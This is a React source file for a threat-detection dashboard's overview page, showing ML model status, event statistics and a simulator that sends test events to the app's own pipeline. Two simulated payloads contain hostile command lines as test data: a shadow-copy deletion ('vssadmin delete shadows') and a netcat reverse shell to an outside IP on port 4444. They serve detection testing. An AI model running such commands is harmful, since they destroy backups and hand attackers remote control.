import React, { useState } from 'react';
import {
  Activity,
  ShieldCheck,
  AlertTriangle,
  Flame,
  Bell,
  Cpu,
  Send,
  RefreshCw,
} from 'lucide-react';
import { api, formatShortTime, getClassBadge, scoreColor } from '../services/api';

const TEST_SCENARIOS = [
  {
    label: 'Benign App Launch (Notes)',
    style: 'btn-benign',
    payload: {
      event_category: 'application',
      event_type: 'PROCESS_STARTED',
      application_name: 'Notes',
      username: 'local_user',
      description: 'Application Notes started normally by user',
      cpu_percent: 4.2,
      memory_mb: 120,
      source: 'simulator',
      action: 'PROCESS_STARTED',
    },
  },
  {
    label: 'Multiple Failed Logins',
    style: 'btn-suspicious',
    payload: {
      event_category: 'authentication',
      event_type: 'FAILED_LOGIN',
      username: 'admin',
      auth_status: 'FAILED',
      auth_method: 'ssh',
      src_ip: '198.51.100.77',
      dst_port: 22,
      failure_count_window: 6,
      is_privileged: true,
      description: 'Multiple failed login attempts for invalid user admin via SSH',
      source: 'simulator',
    },
  },
  {
    label: 'Ransomware / Shadow Delete',
    style: 'btn-dangerous',
    payload: {
      event_category: 'application',
      event_type: 'SUSPICIOUS_PROCESS',
      application_name: 'vssadmin',
      username: 'root',
      is_privileged: true,
      cpu_percent: 91.5,
      memory_mb: 2400,
      command_line: 'vssadmin delete shadows /all /quiet; encrypting files with .locked extension',
      description: 'Potential ransomware activity: shadow copy deletion and file encryption detected',
      source: 'simulator',
    },
  },
  {
    label: 'Reverse Shell Connection',
    style: 'btn-dangerous',
    payload: {
      event_category: 'network',
      event_type: 'NETWORK_CONNECTION',
      application_name: 'nc',
      protocol: 'TCP',
      src_ip: '192.168.1.45',
      src_port: 52100,
      dst_ip: '185.220.101.42',
      dst_port: 4444,
      connection_status: 'ESTABLISHED',
      direction: 'OUTBOUND',
      command_line: 'nc -e /bin/sh 185.220.101.42 4444',
      description: 'Suspicious reverse shell outbound TCP connection on port 4444',
      source: 'simulator',
    },
  },
];

export default function OverviewPage({ stats, recentEvents, onRefresh, onNavigate }) {
  const [sending, setSending] = useState(false);
  const [lastResult, setLastResult] = useState(null);
  const [customMsg, setCustomMsg] = useState('');
  const [customApp, setCustomApp] = useState('');

  const summary = stats?.summary || {};
  const liveModels = stats?.live_model_status || {};
  const modelList = liveModels.models || [
    liveModels.isolation_forest || { name: 'Isolation Forest', tier: 'fast', status: 'NOT TRAINED', file_path: 'ml_models/saved_models/isolation_forest.joblib' },
    liveModels.xgboost || { name: 'XGBoost Classifier', tier: 'fast', status: 'NOT TRAINED', file_path: 'ml_models/saved_models/xgboost_classifier.json' },
    liveModels.autoencoder || { name: 'Autoencoder', tier: 'fast', status: 'NOT TRAINED', file_path: 'ml_models/saved_models/autoencoder.pt' },
    liveModels.bilstm_gru || { name: 'BiLSTM-GRU', tier: 'deep', status: 'NOT TRAINED', file_path: 'ml_models/saved_models/bilstm_gru.pt' },
    liveModels.transformer || { name: 'Transformer', tier: 'deep', status: 'NOT TRAINED', file_path: 'ml_models/saved_models/transformer_encoder.pt' },
    liveModels.gnn || { name: 'GNN (GAT)', tier: 'deep', status: 'NOT TRAINED', file_path: 'ml_models/saved_models/gnn_gat.pt' },
  ];
  const anyUntrained = modelList.some((m) => m.status !== 'TRAINED');

  const triggerScenario = async (payload) => {
    setSending(true);
    try {
      const res = await api.post('/events/ingest', payload);
      setLastResult(res.data);
      onRefresh?.();
    } catch (err) {
      setLastResult({ error: err.response?.data?.detail || err.message });
    } finally {
      setSending(false);
    }
  };

  const handleCustomSubmit = async (e) => {
    e.preventDefault();
    if (!customMsg.trim()) return;
    await triggerScenario({
      event_category: customApp.trim() ? 'application' : 'system',
      event_type: 'MANUAL_TEST_EVENT',
      application_name: customApp.trim() || undefined,
      description: customMsg.trim(),
      source: 'simulator',
    });
    setCustomMsg('');
    setCustomApp('');
  };

  return (
    <>
      {anyUntrained && (
        <div className="notice">
          <AlertTriangle size={16} style={{ flexShrink: 0, marginTop: 2 }} />
          <div>
            <strong>Models Not Fully Trained:</strong> Run <code className="mono">.venv/bin/python train_models.py</code> inside{' '}
            <code className="mono">logzero/</code> to train, save, and verify all 6 models.
            Status is reported honestly — no fabricated predictions are displayed.
          </div>
        </div>
      )}

      <div className="kpi-grid">
        <div className="kpi-card">
          <div className="kpi-label"><span>Events Analysed</span><Activity size={14} /></div>
          <div className="kpi-value">{summary.total_events_analyzed ?? 0}</div>
          <div className="kpi-foot">{summary.total_raw_events ?? 0} raw events across 4 tables</div>
        </div>
        <div className="kpi-card">
          <div className="kpi-label"><span>Benign</span><ShieldCheck size={14} color="#10b981" /></div>
          <div className="kpi-value" style={{ color: '#34d399' }}>{summary.total_benign ?? 0}</div>
          <div className="kpi-foot">Normal baseline activity</div>
        </div>
        <div className="kpi-card">
          <div className="kpi-label"><span>Suspicious</span><AlertTriangle size={14} color="#f59e0b" /></div>
          <div className="kpi-value" style={{ color: '#fbbf24' }}>{summary.total_suspicious ?? 0}</div>
          <div className="kpi-foot">{summary.detected_anomalies ?? 0} anomalies flagged</div>
        </div>
        <div className="kpi-card">
          <div className="kpi-label"><span>Dangerous</span><Flame size={14} color="#ef4444" /></div>
          <div className="kpi-value" style={{ color: '#f87171' }}>{summary.total_dangerous ?? 0}</div>
          <div className="kpi-foot">{summary.failed_login_attempts ?? 0} failed logins recorded</div>
        </div>
        <div className="kpi-card">
          <div className="kpi-label"><span>Security Alerts</span><Bell size={14} color="#22d3ee" /></div>
          <div className="kpi-value" style={{ color: '#22d3ee' }}>{summary.total_alerts ?? 0}</div>
          <div className="kpi-foot">{summary.open_alerts ?? 0} open / investigating</div>
        </div>
        <div className="kpi-card">
          <div className="kpi-label"><span>Avg Latency</span><Cpu size={14} /></div>
          <div className="kpi-value" style={{ color: '#22d3ee' }}>
            {summary.avg_latency_ms ?? 0}<span style={{ fontSize: 13, color: '#64748b' }}> ms</span>
          </div>
          <div className="kpi-foot">
            Fast: {summary.fast_path_count ?? 0} &bull; Deep: {summary.deep_path_count ?? 0}
          </div>
        </div>
      </div>

      <div className="card">
        <div className="card-header">
          <div>
            <div className="card-title">All 6 ML / DL Models — Runtime Status</div>
            <div className="card-subtitle">
              Fast path runs on every event (IF + XGB + AE). Deep path (BiLSTM-GRU + Transformer + GNN) activates when score &gt; {liveModels.fast_path_threshold ?? 30} or models disagree.
            </div>
          </div>
          <button className="btn btn-sm" onClick={onRefresh}>
            <RefreshCw size={13} /> Refresh
          </button>
        </div>
        <div className="grid-3">
          {modelList.map((m) => (
            <div
              key={m.key || m.name}
              style={{
                padding: '12px 14px',
                borderRadius: 8,
                background: 'var(--bg-input)',
                border: '1px solid var(--border)',
                display: 'flex',
                flexDirection: 'column',
                gap: 6,
              }}
            >
              <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 8 }}>
                <div style={{ fontWeight: 600, fontSize: 13.5 }}>{m.name}</div>
                <span className={getClassBadge(m.status)}>{m.status}</span>
              </div>
              <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
                <span className={`badge ${m.tier === 'deep' ? 'badge-suspicious' : 'badge-info'}`} style={{ fontSize: 10 }}>
                  {m.tier === 'deep' ? 'DEEP PATH' : 'FAST PATH'}
                </span>
              </div>
              <div className="mono" style={{ fontSize: 10.5, color: 'var(--text-muted)', wordBreak: 'break-all' }}>
                {m.file_path}
              </div>
              {m.error && (
                <div style={{ fontSize: 11, color: '#f87171' }}>{m.error}</div>
              )}
            </div>
          ))}
        </div>
      </div>

      <div className="card">
        <div className="card-header">
          <div>
            <div className="card-title">Controlled Pipeline Test Simulator</div>
            <div className="card-subtitle">
              Sends clearly tagged <code className="mono">source="simulator"</code> events through the real 6-model + SQLite pipeline
            </div>
          </div>
        </div>

        <div style={{ display: 'flex', flexWrap: 'wrap', gap: 8, marginBottom: 12 }}>
          {TEST_SCENARIOS.map((sc) => (
            <button
              key={sc.label}
              disabled={sending}
              className={`btn btn-sm ${sc.style}`}
              onClick={() => triggerScenario(sc.payload)}
            >
              {sc.label}
            </button>
          ))}
        </div>

        <form onSubmit={handleCustomSubmit} style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
          <input
            className="input"
            style={{ width: 150 }}
            placeholder="App name (opt.)"
            value={customApp}
            onChange={(e) => setCustomApp(e.target.value)}
          />
          <input
            className="input"
            style={{ flex: 1, minWidth: 200 }}
            placeholder="Enter custom log message to score..."
            value={customMsg}
            onChange={(e) => setCustomMsg(e.target.value)}
          />
          <button type="submit" disabled={sending} className="btn btn-primary btn-sm">
            <Send size={13} /> Analyze
          </button>
        </form>

        {lastResult && (
          <div
            className="mono"
            style={{
              marginTop: 12,
              padding: 12,
              borderRadius: 6,
              background: 'var(--bg-primary)',
              border: '1px solid var(--border)',
              fontSize: 12,
              lineHeight: 1.65,
            }}
          >
            {lastResult.error ? (
              <span style={{ color: '#f87171' }}>Error: {lastResult.error}</span>
            ) : (
              <>
                <div>
                  Path: <span className={`badge ${lastResult.path_used === 'DEEP' ? 'badge-suspicious' : 'badge-info'}`}>{lastResult.path_used || 'FAST'}</span>{' '}
                  &bull; Latency: <strong>{lastResult.inference_latency_ms} ms</strong>{' '}
                  &bull; Threat Score: <strong style={{ color: scoreColor(lastResult.threat_score) }}>{lastResult.threat_score}/100</strong>{' '}
                  &bull; Final: <span className={getClassBadge(lastResult.final_classification)}>{lastResult.final_classification}</span>
                </div>
                <div>
                  Fast Path — IF: <strong>{lastResult.isolation_forest_result}</strong> | XGB: <strong>{lastResult.xgboost_prediction}</strong> | AE Error: <strong>{lastResult.ae_error ?? '—'}</strong> ({lastResult.ae_is_anomaly ? 'Anomaly' : 'Normal'})
                </div>
                {lastResult.path_used === 'DEEP' && (
                  <div>
                    Deep Path — BiLSTM-GRU: <strong>{lastResult.seq_probs ? JSON.stringify(lastResult.seq_probs) : '—'}</strong> | Transformer: <strong>{lastResult.transformer_probs ? JSON.stringify(lastResult.transformer_probs) : '—'}</strong> | GNN Score: <strong>{lastResult.gnn_score ?? '—'}/100</strong> {lastResult.campaign_id ? `(${lastResult.campaign_id})` : ''}
                  </div>
                )}
              </>
            )}
          </div>
        )}
      </div>

      <div className="card">
        <div className="card-header">
          <div>
            <div className="card-title">Recent Detection Stream (SQLite + WebSocket)</div>
            <div className="card-subtitle">Real-time updates appear automatically without page refresh</div>
          </div>
          <button className="btn btn-sm btn-primary" onClick={() => onNavigate('live-logs')}>
            Open Live Logs
          </button>
        </div>
        {recentEvents.length === 0 ? (
          <div className="empty-state">
            <div>No events stored in SQLite yet.</div>
            <div style={{ fontSize: 12 }}>
              Start the laptop monitoring agent (<code className="mono">python agent/monitor_agent.py</code>) or trigger a test event above.
            </div>
          </div>
        ) : (
          <div className="table-wrap">
            <table>
              <thead>
                <tr>
                  <th>Time</th>
                  <th>Source</th>
                  <th>Category</th>
                  <th>Application</th>
                  <th>Event</th>
                  <th>Isolation Forest</th>
                  <th>XGBoost</th>
                  <th>Threat Score</th>
                  <th>Status</th>
                </tr>
              </thead>
              <tbody>
                {recentEvents.slice(0, 10).map((ev) => (
                  <tr key={ev.id}>
                    <td className="mono" style={{ whiteSpace: 'nowrap', fontSize: 11.5 }}>{formatShortTime(ev.timestamp)}</td>
                    <td><span className="badge badge-neutral">{ev.source}</span></td>
                    <td>{ev.event_category}</td>
                    <td className="mono">{ev.application_name || '—'}</td>
                    <td>{ev.event_type}</td>
                    <td><span className={getClassBadge(ev.isolation_forest_result)}>{ev.isolation_forest_result || '—'}</span></td>
                    <td><span className={getClassBadge(ev.xgboost_prediction)}>{ev.xgboost_prediction || '—'}</span></td>
                    <td>
                      <div className="score-bar-wrap">
                        <div className="score-bar-track">
                          <div
                            className="score-bar-fill"
                            style={{ width: `${Math.min(100, ev.threat_score || 0)}%`, background: scoreColor(ev.threat_score) }}
                          />
                        </div>
                        <span className="mono" style={{ fontSize: 11.5 }}>{ev.threat_score ?? 0}</span>
                      </div>
                    </td>
                    <td><span className={getClassBadge(ev.final_classification)}>{ev.final_classification}</span></td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </div>
    </>
  );
}
